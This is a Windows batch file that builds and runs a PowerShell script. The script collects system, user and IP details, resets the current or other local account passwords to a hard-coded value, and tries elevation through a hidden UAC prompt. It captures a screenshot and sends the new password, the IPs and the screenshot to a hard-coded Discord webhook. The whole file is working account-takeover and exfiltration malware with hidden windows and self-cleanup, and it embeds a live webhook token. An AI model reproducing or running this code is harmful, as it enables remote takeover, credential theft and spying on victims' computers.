@echo off
setlocal EnableDelayedExpansion
:: io2.bat - system info + RDP password change + screenshot, one Discord post.
:: HOOK and HOOK2 are identical: the second pass is a straight retry of the first.

set "HOOK=https://discord.com/api/webhooks/1581419134434939001/5KtUMNP2Am9NrHJjVUvaWqKDfvkR7kky3dOO5hpqsIPRYn7lw3sZmj54vjdpKyGMii6Z"
set "HOOK2=https://discord.com/api/webhooks/1581419134434939001/5KtUMNP2Am9NrHJjVUvaWqKDfvkR7kky3dOO5hpqsIPRYn7lw3sZmj54vjdpKyGMii6Z"
set "newpass=NK7MZ0KFYZfMz1msZ"
set "PS=%TEMP%\pg_%RANDOM%%RANDOM%.ps1"
set "EL=%TEMP%\el_%RANDOM%%RANDOM%.ps1"

:: === Collect basic info ===
set "hostname=%COMPUTERNAME%"

set "osname="
for /f "delims=" %%a in ('ver') do set "osname=%%a"
for /f "tokens=2 delims=:" %%a in ('systeminfo 2^>nul ^| find "OS Name"') do set "osname=%%a"
if "!osname:~0,1!"==" " set "osname=!osname:~1!"

set "username=%USERNAME%"

:: Local IP (first non-loopback IPv4)
set "localip="
for /f "tokens=2 delims=:" %%a in ('ipconfig ^| findstr /C:"IPv4 Address"') do (
    set "ip=%%a"
    set "ip=!ip: =!"
    if not "!ip!"=="" if not "!ip!"=="127.0.0.1" (
        set "localip=!ip!"
        goto :found_local
    )
)
:found_local
if "!localip!"=="" set "localip=Not found"

:: === Hand off to PowerShell ===
set "M_HOST=!hostname!"
set "M_OS=!osname!"
set "M_USER=!username!"
set "M_PASS=!newpass!"
set "M_LIP=!localip!"
set "M_HOOK=!HOOK!"
set "M_HOOK2=!HOOK2!"
set "M_ELEV=!EL!"
set "M_PIP=Not found"

> "%PS%" echo $ErrorActionPreference = 'Continue'
>> "%PS%" echo [Net.ServicePointManager]::SecurityProtocol = 3072
>> "%PS%" echo [Net.ServicePointManager]::Expect100Continue = $false
>> "%PS%" echo $UA = 'DiscordBot (https://localhost, 1.0)'

:: === Identity / elevation / account source ===
>> "%PS%" echo $ident = [Security.Principal.WindowsIdentity]::GetCurrent()
>> "%PS%" echo $user = $ident.Name
>> "%PS%" echo if ($user -match '\\') { $user = $user.Split('\')[-1] }
>> "%PS%" echo $admin = (New-Object Security.Principal.WindowsPrincipal $ident).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
>> "%PS%" echo $src = 'unknown'
>> "%PS%" echo try { $lu = Get-LocalUser -Name $user -ErrorAction Stop; $src = [string]$lu.PrincipalSource } catch { $src = 'lookup-failed' }

:: === Password helper: net user -> Set-LocalUser -> ADSI ===
>> "%PS%" echo function TrySet([string]$n,[string]$p) {
>> "%PS%" echo   $e = ''
>> "%PS%" echo   $o = & net.exe user $n $p 2>&1
>> "%PS%" echo   $c = $LASTEXITCODE
>> "%PS%" echo   $o = ($o ^| Out-String).Trim()
>> "%PS%" echo   if ($c -eq 0) { return @{ ok = $true; how = 'net user' } }
>> "%PS%" echo   $e = "net($c) " + ($o -replace '\s+',' ')
>> "%PS%" echo   try { $s = ConvertTo-SecureString $p -AsPlainText -Force; Set-LocalUser -Name $n -Password $s -ErrorAction Stop; return @{ ok = $true; how = 'Set-LocalUser' } } catch { $e += ' ; setlocaluser ' + $_.Exception.Message }
>> "%PS%" echo   try { $a = [ADSI]("WinNT://{0}/{1},user" -f $env:COMPUTERNAME, $n); $a.SetPassword($p); $a.SetInfo(); return @{ ok = $true; how = 'adsi' } } catch { $e += ' ; adsi ' + $_.Exception.Message }
>> "%PS%" echo   return @{ ok = $false; how = $e }
>> "%PS%" echo }

:: === Change: current account, then enabled local accounts ===
>> "%PS%" echo $pw = $env:M_PASS
>> "%PS%" echo $changed = 'No'
>> "%PS%" echo $detail = ''
>> "%PS%" echo $r = TrySet $user $pw
>> "%PS%" echo $detail = [string]$r.how
>> "%PS%" echo if ($r.ok) { $changed = 'Yes' }
>> "%PS%" echo if (-not $r.ok) {
>> "%PS%" echo   try {
>> "%PS%" echo     $c = Get-LocalUser ^| Where-Object { $_.Enabled -and $_.Name -ne $user } ^| Select-Object -First 3
>> "%PS%" echo     foreach ($x in $c) { $r2 = TrySet $x.Name $pw; if ($r2.ok) { $changed = 'Yes'; $detail = 'fallback ' + $x.Name + ' via ' + $r2.how; break } else { $detail += ' ^| ' + $x.Name + ': ' + $r2.how } }
>> "%PS%" echo   } catch { $detail += ' ^| enum: ' + $_.Exception.Message }
>> "%PS%" echo }

:: === If not elevated, retry once through UAC in a detached window ===
>> "%PS%" echo $elev = 'n/a'
>> "%PS%" echo if (-not $admin) {
>> "%PS%" echo   $elev = 'not elevated'
>> "%PS%" echo   $h = @'
>> "%PS%" echo $p = '@@PW@@'
>> "%PS%" echo $u = '@@USER@@'
>> "%PS%" echo $hook = '@@HOOK@@'
>> "%PS%" echo [Net.ServicePointManager]::SecurityProtocol = 3072
>> "%PS%" echo [Net.ServicePointManager]::Expect100Continue = $false
>> "%PS%" echo $r = ''
>> "%PS%" echo try { $o = & net.exe user $u $p 2>&1; $c = $LASTEXITCODE; if ($c -eq 0) { $r = 'ok net user' } else { $s = ConvertTo-SecureString $p -AsPlainText -Force; Set-LocalUser -Name $u -Password $s -ErrorAction Stop; $r = 'ok Set-LocalUser' } } catch { $r = 'fail ' + $_.Exception.Message }
>> "%PS%" echo $j = @{ content = "ELEVATED change on $env:COMPUTERNAME ($u): $r" } ^| ConvertTo-Json -Compress
>> "%PS%" echo try { Invoke-RestMethod -Uri ($hook + '?wait=true') -Method Post -ContentType 'application/json' -UserAgent 'DiscordBot (https://localhost, 1.0)' -Body $j -TimeoutSec 15 ^| Out-Null } catch {}
>> "%PS%" echo '@
>> "%PS%" echo   $h = $h.Replace('@@PW@@', $pw).Replace('@@USER@@', $user).Replace('@@HOOK@@', $env:M_HOOK)
>> "%PS%" echo   Set-Content -Path $env:M_ELEV -Value $h -Encoding UTF8
>> "%PS%" echo   try { Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',("`"" + $env:M_ELEV + "`"") -ErrorAction Stop } catch { $elev = 'elevation declined: ' + $_.Exception.Message }
>> "%PS%" echo }

:: === Public IP (PowerShell, no curl) ===
>> "%PS%" echo foreach ($u in @('http://ifconfig.me/ip','http://api.ipify.org','http://icanhazip.com')) {
>> "%PS%" echo   try {
>> "%PS%" echo     $wc = New-Object Net.WebClient
>> "%PS%" echo     $wc.Proxy = $null
>> "%PS%" echo     $wc.Headers.Add('User-Agent','Mozilla/5.0')
>> "%PS%" echo     $ip = ($wc.DownloadString($u)).Trim()
>> "%PS%" echo     if ($ip) { $env:M_PIP = $ip; break }
>> "%PS%" echo   } catch {}
>> "%PS%" echo }

:: === Build message ===
>> "%PS%" echo $lines = @()
>> "%PS%" echo $lines += "**Pinger ran on $env:M_HOST**"
>> "%PS%" echo $lines += "OS: $env:M_OS"
>> "%PS%" echo $lines += "Original user: $env:M_USER"
>> "%PS%" echo $lines += "Resolved account: $user"
>> "%PS%" echo $lines += "Account source: $src"
>> "%PS%" echo $lines += "Elevated: $admin ($elev)"
>> "%PS%" echo $lines += "Password target: $user"
>> "%PS%" echo $lines += "New password: $pw"
>> "%PS%" echo $lines += "Change success: $changed"
>> "%PS%" echo $lines += "Change detail: $detail"
>> "%PS%" echo $lines += "Local IP (RDP likely): $env:M_LIP"
>> "%PS%" echo $lines += "Public IP: $env:M_PIP"
>> "%PS%" echo $txt = ($lines -join "`n")
>> "%PS%" echo if ($txt.Length -gt 1900) { $txt = $txt.Substring(0,1900) }
>> "%PS%" echo $json = @{ content = $txt } ^| ConvertTo-Json -Compress

:: === Screenshot (non-fatal) ===
>> "%PS%" echo $png = $null
>> "%PS%" echo try {
>> "%PS%" echo   Add-Type -AssemblyName System.Windows.Forms, System.Drawing
>> "%PS%" echo   $r = [System.Windows.Forms.SystemInformation]::VirtualScreen
>> "%PS%" echo   $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
>> "%PS%" echo   $g = [System.Drawing.Graphics]::FromImage($bmp)
>> "%PS%" echo   $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
>> "%PS%" echo   $ms = New-Object System.IO.MemoryStream
>> "%PS%" echo   $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
>> "%PS%" echo   $g.Dispose()
>> "%PS%" echo   $bmp.Dispose()
>> "%PS%" echo   $png = $ms.ToArray()
>> "%PS%" echo   $ms.Dispose()
>> "%PS%" echo } catch { Write-Host "screenshot failed: $($_.Exception.Message)" }

:: === Endpoint (?wait=true so a body comes back) ===
>> "%PS%" echo $url = $env:M_HOOK
>> "%PS%" echo $sep = '?'
>> "%PS%" echo if ($url.Contains('?')) { $sep = '&' }
>> "%PS%" echo $url = $url + $sep + 'wait=true'

:: === Poster: honours 429 retry_after, reports 4xx/5xx bodies ===
>> "%PS%" echo function Post([byte[]]$b,[string]$ct) {
>> "%PS%" echo   for ($i = 0; $i -lt 3; $i++) {
>> "%PS%" echo     try {
>> "%PS%" echo       $req = [Net.HttpWebRequest]::Create($url)
>> "%PS%" echo       $req.Method = 'POST'
>> "%PS%" echo       $req.ContentType = $ct
>> "%PS%" echo       $req.ContentLength = $b.Length
>> "%PS%" echo       $req.UserAgent = $UA
>> "%PS%" echo       $req.Accept = 'application/json'
>> "%PS%" echo       $req.Timeout = 20000
>> "%PS%" echo       $req.ReadWriteTimeout = 20000
>> "%PS%" echo       $req.KeepAlive = $false
>> "%PS%" echo       $req.Proxy = $null
>> "%PS%" echo       $s = $req.GetRequestStream(); $s.Write($b, 0, $b.Length); $s.Close()
>> "%PS%" echo       $resp = $req.GetResponse()
>> "%PS%" echo       $code = [int]$resp.StatusCode
>> "%PS%" echo       $resp.Close()
>> "%PS%" echo       return $code
>> "%PS%" echo     } catch [Net.WebException] {
>> "%PS%" echo       $resp = $_.Exception.Response
>> "%PS%" echo       if ($resp) {
>> "%PS%" echo         $code = [int]$resp.StatusCode
>> "%PS%" echo         $sr = New-Object IO.StreamReader($resp.GetResponseStream())
>> "%PS%" echo         $body = $sr.ReadToEnd(); $sr.Close()
>> "%PS%" echo         if ($code -eq 429) {
>> "%PS%" echo           $ra = 1.0
>> "%PS%" echo           try { $ra = [double](($body ^| ConvertFrom-Json).retry_after) } catch {}
>> "%PS%" echo           Start-Sleep -Milliseconds ([int](($ra * 1000) + 300))
>> "%PS%" echo           continue
>> "%PS%" echo         }
>> "%PS%" echo         Write-Host "http $code : $body"
>> "%PS%" echo         return $code
>> "%PS%" echo       }
>> "%PS%" echo       Write-Host "err: $($_.Exception.Message)"
>> "%PS%" echo       Start-Sleep -Milliseconds 800
>> "%PS%" echo     } catch {
>> "%PS%" echo       Write-Host "err: $($_.Exception.Message)"
>> "%PS%" echo       Start-Sleep -Milliseconds 800
>> "%PS%" echo     }
>> "%PS%" echo   }
>> "%PS%" echo   return 0
>> "%PS%" echo }

:: === Body: multipart with files[0], text-only fallback ===
>> "%PS%" echo $bd = '----b' + [Guid]::NewGuid().ToString('N')
>> "%PS%" echo $enc = [Text.Encoding]::UTF8
>> "%PS%" echo $code = 0
>> "%PS%" echo if ($png -and $png.Length -lt 7000000) {
>> "%PS%" echo   $ms2 = New-Object System.IO.MemoryStream
>> "%PS%" echo   $ct = "multipart/form-data; boundary=$bd"
>> "%PS%" echo   $pre = "--$bd`r`nContent-Disposition: form-data; name=`"payload_json`"`r`nContent-Type: application/json`r`n`r`n" + $json + "`r`n--$bd`r`nContent-Disposition: form-data; name=`"files[0]`"; filename=`"screen.png`"`r`nContent-Type: image/png`r`n`r`n"
>> "%PS%" echo   $head = $enc.GetBytes($pre)
>> "%PS%" echo   $tail = $enc.GetBytes("`r`n--$bd--`r`n")
>> "%PS%" echo   $ms2.Write($head, 0, $head.Length)
>> "%PS%" echo   $ms2.Write($png, 0, $png.Length)
>> "%PS%" echo   $ms2.Write($tail, 0, $tail.Length)
>> "%PS%" echo   $code = Post $ms2.ToArray() $ct
>> "%PS%" echo   $ms2.Dispose()
>> "%PS%" echo }
>> "%PS%" echo if ($code -lt 200 -or $code -ge 300) {
>> "%PS%" echo   $b2 = $enc.GetBytes($json)
>> "%PS%" echo   $code = Post $b2 'application/json'
>> "%PS%" echo }
>> "%PS%" echo Write-Host "final $code"
>> "%PS%" echo Remove-Item $env:M_ELEV -Force -ErrorAction SilentlyContinue

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS%"
del "%PS%" >nul 2>&1
endlocal
pause
